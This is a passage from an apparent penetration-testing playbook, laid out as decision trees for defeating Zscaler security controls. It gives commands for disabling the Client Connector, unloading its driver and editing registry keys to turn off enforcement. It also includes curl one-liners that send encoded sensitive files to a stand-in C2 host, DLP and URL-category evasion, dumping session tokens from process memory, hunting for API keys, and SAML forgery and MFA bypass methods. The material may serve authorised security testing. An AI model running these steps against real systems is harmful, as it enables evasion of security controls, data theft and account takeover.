│          └── NO → ✅ SUCCESS [LOW]
│
└─[ZIA-PROTO-09] Split tunnel exploitation [LOW]
   │  Prereq: Split tunnel configuration
   │  Method: Route traffic through non-Zscaler path
   │
   ├── Is VPN split tunneling enabled alongside Zscaler?
   │   ├── YES → VPN tunnel may bypass Zscaler
   │   │   ├── Route C2 traffic through VPN split tunnel → ✅ SUCCESS
   │   │   └── Identify which subnets/apps go through VPN vs Zscaler
   │   └── NO → All traffic through Zscaler → ⛔ BLOCKED
   │
   └── ALL ZIA-PROTO-* BLOCKED? → Proceed to ZIA-CC-*
```

### 2.4 Client Connector Bypass

```
PHASE 2.4: CLIENT CONNECTOR BYPASS
══════════════════════════════════════════════════════════════════

START → Is Zscaler Client Connector (ZCC) installed? (from RECON-01)
│
├── NO → Traffic forwarded by other means → See ZIA-PAC-*, ZIA-PROTO-*
│
├── YES → ZCC is enforcing traffic forwarding
│
├─[ZIA-CC-01] Disable ZCC service [HIGH]
│  │  Prereq: Local admin or equivalent
│  │  Method: Stop ZCC services to remove enforcement
│  │
│  ├── Do you have local admin access?
│  │   ├── YES
│  │   │   ├── Try: net stop ZSAService
│  │   │   │   ├── Service stops → ✅ SUCCESS — ZCC disabled [HIGH detection]
│  │   │   │   └── Access denied → Tamper protection enabled → ► Try ZIA-CC-02
│  │   │   ├── Try: sc config ZSAService start= disabled
│  │   │   │   ├── Works → ✅ SUCCESS — ZCC won't start on reboot [HIGH]
│  │   │   │   └── Access denied → ► Try ZIA-CC-02
│  │   │   └── Try: taskkill /F /IM ZSAService.exe
│  │   │       ├── Process killed → ✅ SUCCESS (temporary) [HIGH]
│  │   │       └── Access denied → ► Try ZIA-CC-02
│  │   └── NO → Need privesc first → [CLIENT-*]
│  │
├─[ZIA-CC-02] Bypass ZCC tamper protection [HIGH]
│  │  Prereq: Local admin, tamper protection is active
│  │  Method: Circumvent anti-tamper mechanisms
│  │
│  ├── Is the ZCC password/uninstall password set?
│  │   ├── YES → Need password to disable
│  │   │   ├── Can you extract the password? (see CLIENT-*)
│  │   │   │   ├── YES → Use password to disable → ✅ SUCCESS
│  │   │   │   └── NO → ► Try other bypass methods
│  │   │   ├── Is the password stored in registry/config?
│  │   │   │   └── Check HKLM\SOFTWARE\Zscaler Inc.\Zscaler\PasswordHash
│  │   │   └── Brute force the password via ZCC UI?
│  │   │       └── Is there a lockout mechanism? Usually not → ✅ if cracked
│  │   └── NO → No password protection → Direct disable possible
│  │
│  ├── Try: Rename/move ZCC binaries
│  │   ├── rename "C:\Program Files\Zscaler\ZSAService\ZSAService.exe" ZSAService.exe.bak
│  │   │   ├── Works → Service fails to start → ✅ SUCCESS [HIGH]
│  │   │   └── Access denied (protected by permissions or AV) → ⛔ BLOCKED
│  │
│  ├── Try: Modify ZCC configuration to disable enforcement
│  │   ├── Registry: Set strictEnforcement to 0
│  │   │   └── reg add "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v strictEnforcement /t REG_DWORD /d 0 /f
│  │   ├── Works? → ✅ SUCCESS [HIGH]
│  │   └── Ignored/protected? → ⛔ BLOCKED
│  │
│  └── Try: Kill protection driver
│      ├── Is there a Zscaler kernel driver?
│      │   ├── driverquery | findstr -i zscaler
│      │   ├── fltmc | findstr -i zscaler
│      │   ├── Can you unload the driver? (requires admin)
│      │   │   └── fltmc unload ZscalerFilter → ✅ SUCCESS if works [HIGH]
│      │   └── ⛔ BLOCKED if protected
│      └── ► Try ZIA-CC-03
│
├─[ZIA-CC-03] Bypass via diagnostic/revert mode [MEDIUM]
│  │  Prereq: ZCC UI access or RPC access
│  │  Method: Use built-in diagnostic features to disable protection
│  │
│  ├── Is the "Machine Tunnel" diagnostics page accessible?
│  │   ├── YES → Can you disable ZIA/ZPA from diagnostics? (CVE-2023-28802)
│  │   │   ├── YES → ✅ SUCCESS — Disable without password [MEDIUM]
│  │   │   └── NO → Patched → ⛔ BLOCKED
│  │   └── NO → Diagnostics locked → ► Try ZIA-CC-04
│  │
│  ├── Is app revert available?
│  │   ├── Try PERFORM_APP_REVERT RPC call (CVE-2023-41972/CVE-2023-41973)
│  │   │   ├── Version vulnerable? (pre-4.2 Patch 1) → Exploit for SYSTEM → ✅ SUCCESS [HIGH]
│  │   │   └── Patched → ⛔ BLOCKED
│  │   └── ► Try ZIA-CC-04
│  │
├─[ZIA-CC-04] Bypass ZCC via network adapter manipulation [MEDIUM]
│  │  Prereq: Admin or ability to add network adapters
│  │  Method: Add virtual adapter or modify routing to bypass ZCC tunnel
│  │
│  ├── Add virtual network adapter (VPN, TAP, Hyper-V)
│  │   ├── Does ZCC re-route traffic through new adapter?
│  │   │   ├── YES → ⛔ BLOCKED — ZCC hooks all adapters
│  │   │   └── NO → ✅ SUCCESS — traffic via virtual adapter bypasses ZCC
│  │
│  ├── Modify routing table
│  │   ├── route add <C2_IP> mask 255.255.255.255 <gateway> metric 1
│  │   │   ├── ZCC overrides routes? → ⛔ BLOCKED
│  │   │   └── Route takes precedence? → ✅ SUCCESS [MEDIUM]
│  │
│  └── USB tethering / mobile hotspot
│      ├── Connect via phone tethering (separate network path)
│      │   ├── ZCC active on tethered connection?
│      │   │   ├── YES → ZCC re-engages → ⛔ BLOCKED
│      │   │   └── NO → ✅ SUCCESS — tethered traffic bypasses [LOW]
│      └── ► Try ZIA-CC-05
│
├─[ZIA-CC-05] Trusted network detection spoofing [MEDIUM]
│  │  Prereq: Knowledge of trusted network detection method
│  │  Method: Spoof conditions that trigger "trusted network" (ZCC disengages)
│  │
│  ├── How does ZCC detect trusted network?
│  │   ├── DNS-based: Resolves specific internal hostname?
│  │   │   ├── YES → Set up DNS to resolve that hostname → ✅ SUCCESS [MEDIUM]
│  │   │   │   └── Modify hosts file or local DNS to resolve internal hostname
│  │   │   └── NO → Other method
│  │   ├── DHCP-based: Specific DHCP option?
│  │   │   ├── YES → Serve matching DHCP option → ✅ SUCCESS [MEDIUM]
│  │   │   └── NO → Other method
│  │   ├── Network-based: Specific SSID or subnet?
│  │   │   ├── YES → Spoof SSID or subnet → ✅ SUCCESS [MEDIUM]
│  │   │   └── NO → Detection method unknown → Reverse engineer ZCC config
│  │   └── Trusted network detection disabled?
│  │       └── ⛔ BLOCKED — ZCC always enforces
│  │
│  │  # Enumeration: Find trusted network config
│  │  reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v TrustedNetworkName
│  │  reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v TrustedNetworkDomain
│  │  # Check ZCC logs for trusted network detection
│  │  findstr /i "trusted" C:\ProgramData\Zscaler\ZSAService_*.log
│  │
├─[ZIA-CC-06] Bypass via application-specific exclusions [LOW]
│  │  Prereq: Knowledge of excluded applications
│  │  Method: Use excluded applications as tunnel
│  │
│  ├── Are specific applications excluded from ZCC tunnel?
│  │   ├── YES → Which apps?
│  │   │   ├── VPN clients → Use VPN → ✅ SUCCESS
│  │   │   ├── Conferencing (Zoom, Teams) → Tunnel through these → ✅ SUCCESS
│  │   │   ├── Custom apps → Proxy through excluded app → ✅ SUCCESS
│  │   │   └── Inject into excluded app's process → ✅ SUCCESS [HIGH]
│  │   └── NO → No app exclusions → ⛔ BLOCKED
│  │
│  │  # Enumeration: Find app bypass rules
│  │  findstr /i "bypass\|exclude\|skip" C:\ProgramData\Zscaler\ZSAService_*.log
│  │
├─[ZIA-CC-07] Bypass via direct IP connection to Zscaler [MEDIUM]
│  │  Prereq: Knowledge of how ZCC connects to Zscaler cloud
│  │  Method: Intercept/modify ZCC's connection to Zscaler
│  │
│  ├── Can you block ZCC from reaching Zscaler cloud?
│  │   ├── Firewall rule blocking ZEN IPs
│  │   │   ├── Does ZCC fail open (allows direct traffic)?
│  │   │   │   ├── YES → ✅ SUCCESS — direct internet access [MEDIUM]
│  │   │   │   └── NO → ZCC fails closed (blocks all traffic) → ⛔ BLOCKED
│  │   │   └── Does ZCC have a failover mechanism?
│  │   │       └── Does it fall back to a secondary ZEN? → Test all
│  │   └── Can you MITM ZCC's connection to ZEN?
│  │       └── ZCC uses TLS with cert pinning → Likely ⛔ BLOCKED
│  │
└─[ZIA-CC-08] Bypass via VM/container escape [MEDIUM]
   │  Prereq: Ability to run VMs or containers
   │  Method: Run traffic from a VM/container without ZCC
   │
   ├── Can you run a VM (VirtualBox, VMware, Hyper-V)?
   │   ├── YES → VM without ZCC has direct network access? 
   │   │   ├── YES → ✅ SUCCESS — route C2 through VM [LOW detection]
   │   │   └── NO → ZCC on host intercepts VM traffic too → ⛔ BLOCKED
   │   └── NO → VM software blocked → ► Try containers
   ├── Can you run Docker/WSL?
   │   ├── YES → Container network bypasses ZCC?
   │   │   ├── YES → ✅ SUCCESS [LOW]
   │   │   └── NO → ⛔ BLOCKED
   │   └── NO → ⛔ BLOCKED
   │
   └── ALL ZIA-CC-* BLOCKED? → Proceed to ZIA-CAT-*
```

### 2.5 Domain/URL Category Bypass

```
PHASE 2.5: DOMAIN/URL CATEGORY BYPASS
══════════════════════════════════════════════════════════════════

START → Zscaler blocks access based on URL categories
│
├─[ZIA-CAT-01] Category misclassification exploitation [LOW]
│  │  Prereq: Controlled domain
│  │  Method: Register domain categorized as allowed category
│  │
│  ├── Check your domain's Zscaler category
│  │   └── https://sitereview.zscaler.com/ → Look up domain
│  ├── Is your domain categorized as an allowed category?
│  │   ├── YES → ✅ SUCCESS — use domain for C2/exfil [LOW]
│  │   └── NO → Can you change your domain's category?
│  │       ├── New domain (uncategorized) → Often categorized as "Other" → May be allowed
│  │       │   ├── "Other" allowed? → ✅ SUCCESS [LOW]
│  │       │   └── "Other" blocked? → ⛔ BLOCKED
│  │       ├── Request recategorization at sitereview.zscaler.com
│  │       │   └── This takes time and is not guaranteed → ⛔ LIKELY BLOCKED
│  │       └── Use a domain that IS in an allowed category (e.g., cloud provider subdomain)
│  │           └── ► Try ZIA-CAT-02
│  │
├─[ZIA-CAT-02] Subdomain/cloud service abuse [LOW]
│  │  Prereq: Access to cloud services with custom subdomains
│  │  Method: Host C2 on allowed cloud service subdomain
│  │
│  ├── Cloud services typically in allowed categories:
│  │   ├── *.azurewebsites.net → ✅ SUCCESS if Azure allowed
│  │   ├── *.cloudfront.net → ✅ SUCCESS if CloudFront allowed
│  │   ├── *.amazonaws.com → ✅ SUCCESS if AWS allowed
│  │   ├── *.googleapis.com → ✅ SUCCESS if Google allowed
│  │   ├── *.workers.dev → ✅ SUCCESS if Cloudflare allowed
│  │   ├── *.github.io → ✅ SUCCESS if GitHub allowed
│  │   ├── *.herokuapp.com → ✅ SUCCESS if Heroku allowed
│  │   ├── *.ngrok.io → Often blocked → Test
│  │   └── *.firebaseapp.com → ✅ SUCCESS if Firebase allowed
│  │
│  ├── Is the specific cloud service blocked?
│  │   ├── YES → Try another cloud service from the list
│  │   └── NO → ✅ SUCCESS — C2 via allowed cloud service
│  │
├─[ZIA-CAT-03] Domain fronting [MEDIUM]
│  │  Prereq: CDN supporting domain fronting (increasingly rare)
│  │  Method: Use allowed domain in SNI, actual C2 domain in Host header
│  │
│  ├── Does the CDN still support domain fronting?
│  │   ├── CloudFront → Partially disabled since 2018 → Test specific regions
│  │   ├── Azure CDN → Some configs still work → Test
│  │   ├── Cloudflare → Mostly blocked → ⛔ BLOCKED
│  │   ├── Fastly → May work → Test
│  │   └── Google Cloud CDN → Mostly blocked → ⛔ BLOCKED
│  ├── Does Zscaler check Host header against SNI?
│  │   ├── YES → Domain fronting detected → ⛔ BLOCKED
│  │   └── NO → ✅ SUCCESS — traffic appears as allowed domain [LOW]
│  │
├─[ZIA-CAT-04] URL path/parameter-based evasion [LOW]
│  │  Prereq: Zscaler blocks based on full URL patterns
│  │  Method: Obfuscate URL paths to avoid pattern matching
│  │
│  ├── Does Zscaler inspect full URL path?
│  │   ├── YES → Try URL encoding, double encoding, path traversal
│  │   │   ├── URL encoded path bypasses? → ✅ SUCCESS [LOW]
│  │   │   ├── Unicode/UTF-8 encoding? → Test
│  │   │   └── Case variation? → Test
│  │   └── NO → URL path not inspected → ✅ SUCCESS
│  │
├─[ZIA-CAT-05] Newly registered domain (NRD) exploitation [LOW]
│  │  Prereq: Ability to register new domains
│  │  Method: New domains may not be categorized yet
│  │
│  ├── Register fresh domain → Wait for DNS propagation
│  ├── Check categorization → Uncategorized/Other?
│  │   ├── YES → Is uncategorized traffic allowed?
│  │   │   ├── YES → ✅ SUCCESS [LOW]
│  │   │   └── NO → NRD category blocked → ⛔ BLOCKED
│  │   └── NO → Already categorized → Check category
│  │
└─[ZIA-CAT-06] Redirect chain abuse [LOW]
   │  Prereq: Allowed domain that can redirect
   │  Method: Use open redirect on allowed domain to reach C2
   │
   ├── Find open redirect on an allowed/trusted domain
   │   ├── Google: google.com/url?q=<C2> → Usually blocked
   │   ├── Microsoft: login.microsoftonline.com redirect → Test
   │   ├── Other allowed domains with open redirects
   │   └── ✅ SUCCESS if redirect reaches C2 [LOW]
   │
   └── ALL ZIA-CAT-* BLOCKED? → Proceed to ZIA-DLP-*
```

### 2.6 DLP Bypass

```
PHASE 2.6: DLP BYPASS
══════════════════════════════════════════════════════════════════

START → Is Zscaler DLP enabled? (from pre-engagement)
│
├── NO → No DLP → Skip to Phase 3
│
├── YES / UNKNOWN → Test DLP presence and capabilities
│
├─[ZIA-DLP-01] DLP detection fingerprinting [LOW]
│  │  Prereq: Endpoint access
│  │  Method: Test DLP with known-detectable content
│  │
│  ├── Send test data matching common DLP rules:
│  │   ├── Credit card numbers (test patterns)
│  │   ├── SSNs (test patterns)
│  │   ├── Source code patterns
│  │   ├── File type detection (upload .exe, .zip, .7z)
│  │   └── Custom org-specific patterns (if known)
│  ├── Was any test data blocked?
│  │   ├── YES → DLP is active → Map what's detected vs what passes
│  │   │   └── ✅ SUCCESS — DLP fingerprinted
│  │   └── NO → DLP may not be active or only monitors → Test more patterns
│  │
├─[ZIA-DLP-02] Encoding bypass [LOW]
│  │  Prereq: DLP is active
│  │  Method: Encode data to bypass pattern matching
│  │
│  ├── Base64 encoding
│  │   ├── cat sensitive.txt | base64 | curl -d @- https://c2.example.com/upload
│  │   ├── Detected? → YES → ⛔ BLOCKED → ► Try other encoding
│  │   │             → NO → ✅ SUCCESS [LOW]
│  ├── XOR encoding
│  │   ├── Custom XOR encoder → Upload XOR'd data
│  │   ├── Detected? → ⛔/✅
│  ├── ROT13 / Caesar cipher
│  │   ├── Simple substitution → Often bypasses pattern matching
│  │   ├── Detected? → ⛔/✅
│  ├── Hex encoding
│  │   ├── xxd sensitive.txt | curl -d @- https://c2.example.com/upload
│  │   └── Detected? → ⛔/✅
│  ├── Compression (gzip, brotli, zstd)
│  │   ├── gzip sensitive.txt && curl -F 'file=@sensitive.txt.gz' https://c2.example.com/upload
│  │   └── Detected? → ⛔/✅
│  └── AES encryption
│      ├── openssl enc -aes-256-cbc -in sensitive.txt -out encrypted.bin -k password
│      ├── Upload encrypted.bin → DLP cannot inspect encrypted content
│      └── ✅ SUCCESS [LOW] — encryption should always bypass content inspection
│
├─[ZIA-DLP-03] File type bypass [LOW]
│  │  Prereq: DLP blocks specific file types
│  │  Method: Alter file to bypass type detection
│  │
│  ├── Rename file extension
│  │   ├── sensitive.xlsx → sensitive.txt → Detected? ⛔/✅
│  ├── Embed in allowed container
│  │   ├── Embed in image (steganography) → [ZIA-DLP-05]
│  │   ├── Embed in PDF → Detected? ⛔/✅
│  │   ├── Embed in .docx (it's a zip) → Detected? ⛔/✅
│  ├── Change magic bytes
│  │   ├── Prepend innocent magic bytes → May fool type detection
│  │   └── Detected? → ⛔/✅
│  └── Split into chunks
│      ├── Split file into N parts → Upload separately → Reassemble at C2
│      └── DLP won't see complete sensitive data → ✅ SUCCESS [LOW]
│
├─[ZIA-DLP-04] Channel bypass [MEDIUM]
│  │  Prereq: DLP inspects specific channels
│  │  Method: Use uninspected channel for exfil
│  │
│  ├── DLP inspects HTTP/HTTPS uploads → Use alternate channel:
│  │   ├── DNS exfiltration → [EXFIL-03]
│  │   ├── ICMP exfiltration → [EXFIL-04]
│  │   ├── SMTP (if outbound email allowed) → ✅ SUCCESS
│  │   ├── Cloud sync (OneDrive/Dropbox/Google Drive) → Personal account?
│  │   │   ├── Allowed → ✅ SUCCESS [MEDIUM]
│  │   │   └── Blocked → ⛔ BLOCKED
│  │   └── USB/physical → Out of Zscaler's scope → ✅ SUCCESS
│  │
├─[ZIA-DLP-05] Steganography [LOW]
│  │  Prereq: Steganography tools available
│  │  Method: Embed data in images or media files
│  │
│  ├── Tools: steghide, stegano, openstego, zsteg
│  ├── Embed data in JPEG/PNG → Upload image to allowed service
│  │   ├── steghide embed -cf image.jpg -ef sensitive.txt -p password
│  │   └── DLP detects steganography? → Very unlikely → ✅ SUCCESS [LOW]
│  │
└─[ZIA-DLP-06] Slow exfiltration [LOW]
   │  Prereq: Patience
   │  Method: Exfil data slowly to avoid rate/volume triggers
   │
   ├── Trickle data via normal-looking web requests
   │   ├── Encode data in URL parameters, cookies, or headers
   │   ├── One small chunk per request, spread over hours/days
   │   └── ✅ SUCCESS [LOW] — volume-based DLP won't trigger
   │
   └── ALL ZIA-DLP-* BLOCKED? → Proceed to Phase 3
```

---

## Phase 3: ZPA Bypass Decision Tree

```
PHASE 3: ZPA BYPASS
══════════════════════════════════════════════════════════════════

START → Is ZPA (Zscaler Private Access) deployed? (from P0-01)
│
├── NO → Skip to Phase 4
│
├── YES → ZPA controls access to internal applications
│
├─[ZPA-01] Application discovery [LOW]
│  │  Prereq: Authenticated user session
│  │  Method: Enumerate applications accessible via ZPA
│  │
│  ├── Check ZCC UI → ZPA tab → Visible applications
│  ├── Browser: Attempt access to known internal hostnames
│  ├── DNS: Resolve internal hostnames → Do they resolve via ZPA?
│  │   ├── nslookup internal-app.corp.local
│  │   └── If resolves to 100.64.x.x (CGNAT range) → ZPA is proxying
│  ├── Port scan discovered applications
│  │   ├── nmap -sT -p- internal-app.corp.local
│  │   └── What ports are exposed through ZPA? ✅ SUCCESS
│  ├── Try accessing applications NOT in your policy
│  │   ├── Can you reach apps assigned to other user groups?
│  │   │   ├── YES → ✅ SUCCESS — policy bypass [HIGH]
│  │   │   └── NO → Access denied → Expected behavior
│  │
│  │  # Enumerate ZPA-accessible applications
│  │  # Check ZPA logs on endpoint:
│  │  findstr /i "application\|segment\|connector" C:\ProgramData\Zscaler\ZPA_*.log
│  │
├─[ZPA-02] Access policy bypass [MEDIUM]
│  │  Prereq: Authenticated to ZPA
│  │  Method: Bypass access policies to reach unauthorized apps
│  │
│  ├── Policy based on user identity?
│  │   ├── Can you obtain another user's token/session? → [AUTH-*]
│  │   │   ├── YES → Access their authorized apps → ✅ SUCCESS
│  │   │   └── NO → ► Try group-based bypass
│  │   └── Policy based on group membership?
│  │       ├── Can you add yourself to authorized group?
│  │       │   ├── YES → ✅ SUCCESS
│  │       │   └── NO → ⛔ BLOCKED
│  │
│  ├── Policy based on device posture?
│  │   └── ► See ZPA-03
│  │
│  ├── Try direct IP access to App Connector
│  │   ├── If you know the App Connector's internal IP
│  │   │   ├── Can you bypass ZPA and reach App Connector directly?
│  │   │   │   ├── YES → ✅ SUCCESS — access apps without ZPA policy [MEDIUM]
│  │   │   │   └── NO → App Connector only accepts ZPA-brokered connections → ⛔ BLOCKED
│  │
│  └── Try accessing application segments not in policy
│      ├── Wildcard app segments? (*.corp.local)
│      │   ├── YES → Access any host in the wildcard → ✅ SUCCESS
│      │   └── NO → Specific app segments only → Test each
│      └── ⛔ BLOCKED if all policies enforced correctly
│
├─[ZPA-03] Posture check bypass [MEDIUM]
│  │  Prereq: ZPA enforces device posture checks
│  │  Method: Spoof or manipulate posture data
│  │
│  ├── What posture checks are enforced?
│  │   ├── OS version → Can you spoof OS version in registry?
│  │   │   ├── YES → Modify registry to report compliant version → ✅ SUCCESS [MEDIUM]
│  │   │   └── NO → ⛔ BLOCKED
│  │   ├── Antivirus status → Can you spoof AV running?
│  │   │   ├── YES → Modify WMI/Security Center → ✅ SUCCESS [MEDIUM]
│  │   │   └── NO → ⛔ BLOCKED
│  │   ├── Disk encryption → Can you spoof BitLocker status?
│  │   │   ├── YES → Modify WMI → ✅ SUCCESS [MEDIUM]
│  │   │   └── NO → ⛔ BLOCKED
│  │   ├── Domain joined → Can you spoof domain join?
│  │   │   └── Modify registry keys → ✅ SUCCESS if checked via registry
│  │   ├── Firewall status → Can you spoof firewall enabled?
│  │   │   └── Modify WMI → ✅ SUCCESS [MEDIUM]
│  │   ├── Client certificate → Can you obtain/forge client cert?
│  │   │   ├── Extract from another device → ✅ SUCCESS
│  │   │   └── ⛔ BLOCKED if certificate validation is strict
│  │   └── Custom posture check → Reverse engineer what's checked
│  │       └── Process Monitor on ZCC to see what it reads → ✅ if spoofable
│  │
│  │  # Posture check enumeration
│  │  # Monitor what ZCC reads during posture evaluation:
│  │  # Use Process Monitor (procmon) filtered on ZSAService.exe
│  │  # Filter: Process Name contains ZSA → Operation is RegQueryValue or ReadFile
│  │
├─[ZPA-04] Session/token attacks [MEDIUM]
│  │  Prereq: Intercepted or extracted ZPA tokens
│  │  Method: Replay, forge, or steal ZPA session tokens
│  │
│  ├── Where are ZPA tokens stored?
│  │   ├── In memory (ZSAService process) → Dump with mimikatz/procdump
│  │   │   ├── procdump -ma ZSAService.exe ZSAService.dmp
│  │   │   ├── strings ZSAService.dmp | findstr "eyJ" → JWT tokens
│  │   │   └── Token found? → ✅ SUCCESS → Replay on another device
│  │   ├── In registry → reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler\ZPA"
│  │   ├── In config files → Search C:\ProgramData\Zscaler\ for tokens
│  │   └── In Windows Credential Manager
│  │       └── cmdkey /list | findstr -i zscaler
│  │
│  ├── Token replay
│  │   ├── Copy token to another machine → Does it work?
│  │   │   ├── YES → ✅ SUCCESS — session hijack [MEDIUM]
│  │   │   └── NO → Token bound to device → ⛔ BLOCKED
│  │
│  ├── Token expiration
│  │   ├── How long are ZPA tokens valid?
│  │   ├── Can you refresh expired tokens?
│  │   └── Is there a refresh token that's longer-lived?
│  │
│  └── SAML assertion manipulation → [AUTH-02]
│
├─[ZPA-05] App Connector attacks [HIGH]
│  │  Prereq: Network access to App Connector infrastructure
│  │  Method: Attack the App Connector itself
│  │
│  ├── Can you identify App Connector VMs/containers?
│  │   ├── YES → Enumerate App Connector
│  │   │   ├── What OS is the App Connector running?
│  │   │   ├── What services are exposed?
│  │   │   ├── Is the App Connector's management interface accessible?
│  │   │   │   ├── Default credentials? → ✅ SUCCESS [HIGH]
│  │   │   │   └── Hardened → ⛔ BLOCKED
│  │   │   ├── Can you compromise the App Connector host?
│  │   │   │   ├── YES → Full access to internal network segment → ✅ SUCCESS [HIGH]
│  │   │   │   └── NO → ⛔ BLOCKED
│  │   │   └── Can you MITM App Connector ↔ Zscaler cloud?
│  │   │       └── TLS with cert pinning → ⛔ BLOCKED
│  │   └── NO → Cannot identify App Connectors → ⛔ BLOCKED
│  │
└─[ZPA-06] ZPA lateral movement [MEDIUM]
   │  Prereq: Access to one ZPA-protected application
   │  Method: Pivot from authorized app to other internal resources
   │
   ├── From authorized application, can you reach other internal hosts?
   │   ├── App Connector routes to full subnet? → Scan subnet from app
   │   │   ├── YES → ✅ SUCCESS — lateral movement via ZPA [MEDIUM]
   │   │   └── NO → App Connector only routes to specific IPs → Limited
   ├── Can you abuse application functionality?
   │   ├── SSRF from web app → Reach internal services → ✅ SUCCESS
   │   ├── SQL injection → Access DB → Pivot → ✅ SUCCESS
   │   └── Command injection → Shell on internal server → ✅ SUCCESS
   │
   └── ALL ZPA-* BLOCKED? → Proceed to Phase 4
```

---

## Phase 4: Authentication Attack Decision Tree

```
PHASE 4: AUTHENTICATION ATTACKS
══════════════════════════════════════════════════════════════════

START
│
├─[AUTH-01] Zscaler admin portal attacks [MEDIUM]
│  │  Prereq: Identified admin portal URL (from RECON-02)
│  │  URL: https://admin.<cloud>.net
│  │
│  ├── Is admin portal accessible from your network?
│  │   ├── YES
│  │   │   ├── Default credentials?
│  │   │   │   └── admin@<org> / password → Very unlikely but test → ⛔/✅
│  │   │   ├── Brute force login?
│  │   │   │   ├── Rate limiting in place? → Usually yes → ⛔ BLOCKED
│  │   │   │   └── No rate limiting? → ✅ SUCCESS if creds found [HIGH]
│  │   │   ├── Credential stuffing (leaked creds)?
│  │   │   │   └── Check breach databases for admin emails → ⛔/✅
│  │   │   ├── Is admin portal behind SSO?
│  │   │   │   ├── YES → Attack the IdP instead → [AUTH-02]
│  │   │   │   └── NO → Direct login → Test password policies
│  │   │   └── Admin portal API endpoints?
│  │   │       └── ► See AUTH-03
│  │   └── NO → Admin portal restricted to specific IPs → ⛔ BLOCKED
│  │
├─[AUTH-02] SAML/SSO attacks [MEDIUM]
│  │  Prereq: Zscaler integrated with IdP
│  │  Method: Attack SAML flow between IdP and Zscaler
│  │
│  ├── SAML Response manipulation
│  │   ├── Intercept SAML response (Burp Suite)
│  │   │   ├── Is SAML response signed?
│  │   │   │   ├── YES → Is signature properly validated?
│  │   │   │   │   ├── YES → ⛔ BLOCKED
│  │   │   │   │   └── NO → Modify SAML attributes → ✅ SUCCESS [MEDIUM]
│  │   │   │   │       ├── Change NameID to admin user
│  │   │   │   │       ├── Change group membership attributes
│  │   │   │   │       └── Change role attributes
│  │   │   │   └── NO → ✅ SUCCESS — forge SAML response [MEDIUM]
│  │   │   └── Can you replay SAML response?
│  │   │       ├── NotOnOrAfter enforced? → Usually yes → ⛔ BLOCKED
│  │   │       └── Not enforced → ✅ SUCCESS — replay attack
│  │
│  ├── XML Signature Wrapping (XSW) attacks
│  │   ├── Try XSW1-XSW8 variants
│  │   │   ├── Any variant succeeds? → ✅ SUCCESS [MEDIUM]
│  │   │   └── All blocked → ⛔ BLOCKED
│  │   └── Tools: SAML Raider (Burp extension), SAMLextract
│  │
│  ├── IdP-side attacks
│  │   ├── Compromise IdP admin → Full SSO control → ✅ SUCCESS [HIGH]
│  │   ├── Golden SAML (if using ADFS)
│  │   │   ├── Extract token signing certificate from ADFS
│  │   │   │   ├── YES → Forge any SAML assertion → ✅ SUCCESS [HIGH]
│  │   │   │   └── NO → ⛔ BLOCKED
│  │   ├── Silver SAML (if using Entra ID/Azure AD)
│  │   │   ├── Steal/forge app signing key
│  │   │   └── ✅ SUCCESS if key obtained [HIGH]
│  │   └── OAuth/OIDC token theft
│  │       ├── Steal OAuth tokens from IdP → Replay → ✅/⛔
│  │
│  ├── SSO misconfiguration
│  │   ├── Is there a bypass URL (non-SSO login)?
│  │   │   ├── YES → Direct login without SSO → ✅ SUCCESS [MEDIUM]
│  │   │   └── NO → SSO enforced → ⛔ BLOCKED
│  │   ├── Can you register a new user in the IdP?
│  │   │   ├── YES → New user gets default Zscaler policy → ✅ SUCCESS
│  │   │   └── NO → ⛔ BLOCKED
│  │   └── Is multi-factor authentication (MFA) enforced?
│  │       ├── YES → MFA bypass techniques
│  │       │   ├── MFA fatigue/push bombing → ✅/⛔
│  │       │   ├── SIM swap → ✅/⛔
│  │       │   ├── Adversary-in-the-middle (evilginx2) → ✅ SUCCESS [HIGH]
│  │       │   └── Session token theft post-MFA → ✅ SUCCESS [MEDIUM]
│  │       └── NO → Password only → Credential attacks more viable
│  │
├─[AUTH-03] API attacks [MEDIUM]
│  │  Prereq: Zscaler API endpoints identified
│  │  API docs: https://help.zscaler.com/zia/api
│  │
│  ├── Zscaler API uses API keys + admin credentials
│  │   ├── Can you obtain API keys?
│  │   │   ├── Check source code repos (GitHub, GitLab, internal)
│  │   │   │   └── git log --all -p | grep -i "zscaler\|zsapi\|obfuscateApiKey"
│  │   │   ├── Check config management (Terraform, Ansible, Puppet)
│  │   │   │   └── find / -name "*.tf" -exec grep -l "zscaler" {} \;
│  │   │   ├── Check environment variables
│  │   │   │   └── env | grep -i zscaler
│  │   │   ├── Found API key?
│  │   │   │   ├── YES → Authenticate to API → ✅ SUCCESS [MEDIUM]
│  │   │   │   │   └── curl -X POST https://zsapi.zscaler<cloud>.net/api/v1/authenticatedSession \
│  │   │   │   │         -H "Content-Type: application/json" \
│  │   │   │   │         -d '{"apiKey":"<key>","username":"<admin>","password":"<pass>"}'
│  │   │   │   └── NO → ⛔ BLOCKED
│  │   │   └── Check Zscaler admin portal for API key (if you have admin access)
│  │
│  ├── API rate limiting
│  │   ├── Rate limited? → Slow down requests
│  │   └── Not rate limited? → Enumerate aggressively
│  │
│  ├── API endpoint enumeration
│  │   ├── /api/v1/webApplicationRules → Firewall rules
│  │   ├── /api/v1/urlCategories → URL category config
│  │   ├── /api/v1/dlpDictionaries → DLP rules
│  │   ├── /api/v1/users → User listing
│  │   ├── /api/v1/adminUsers → Admin listing
│  │   └── /api/v1/auditlogEntryReport → Audit logs (cover tracks?)
│  │
│  └── API privilege escalation
│      ├── Can read-only API key modify config?
│      │   ├── YES → ✅ SUCCESS — IDOR/privilege escalation
│      │   └── NO → Expected behavior
│      └── Can you create new admin via API?
│          ├── YES → ✅ SUCCESS [HIGH]
│          └── NO → ⛔ BLOCKED
│
└─[AUTH-04] SCIM provisioning attacks [MEDIUM]
   │  Prereq: SCIM integration configured for user provisioning
   │
   ├── Can you access the SCIM endpoint?
   │   ├── SCIM URL: https://scim.zscaler<cloud>.net/<org>/scim
   │   ├── SCIM Bearer token required
   │   │   ├── Token found in config/source? → ✅ SUCCESS
   │   │   └── Token not found → ⛔ BLOCKED
   │   └── SCIM endpoint accessible?
   │       ├── YES → Enumerate/modify users and groups
   │       │   ├── Create new admin user → ✅ SUCCESS [HIGH]
   │       │   ├── Modify group memberships → ✅ SUCCESS [MEDIUM]
   │       │   └── Delete users → ⛔ DESTRUCTIVE (confirm with client)
   │       └── NO → ⛔ BLOCKED
   │
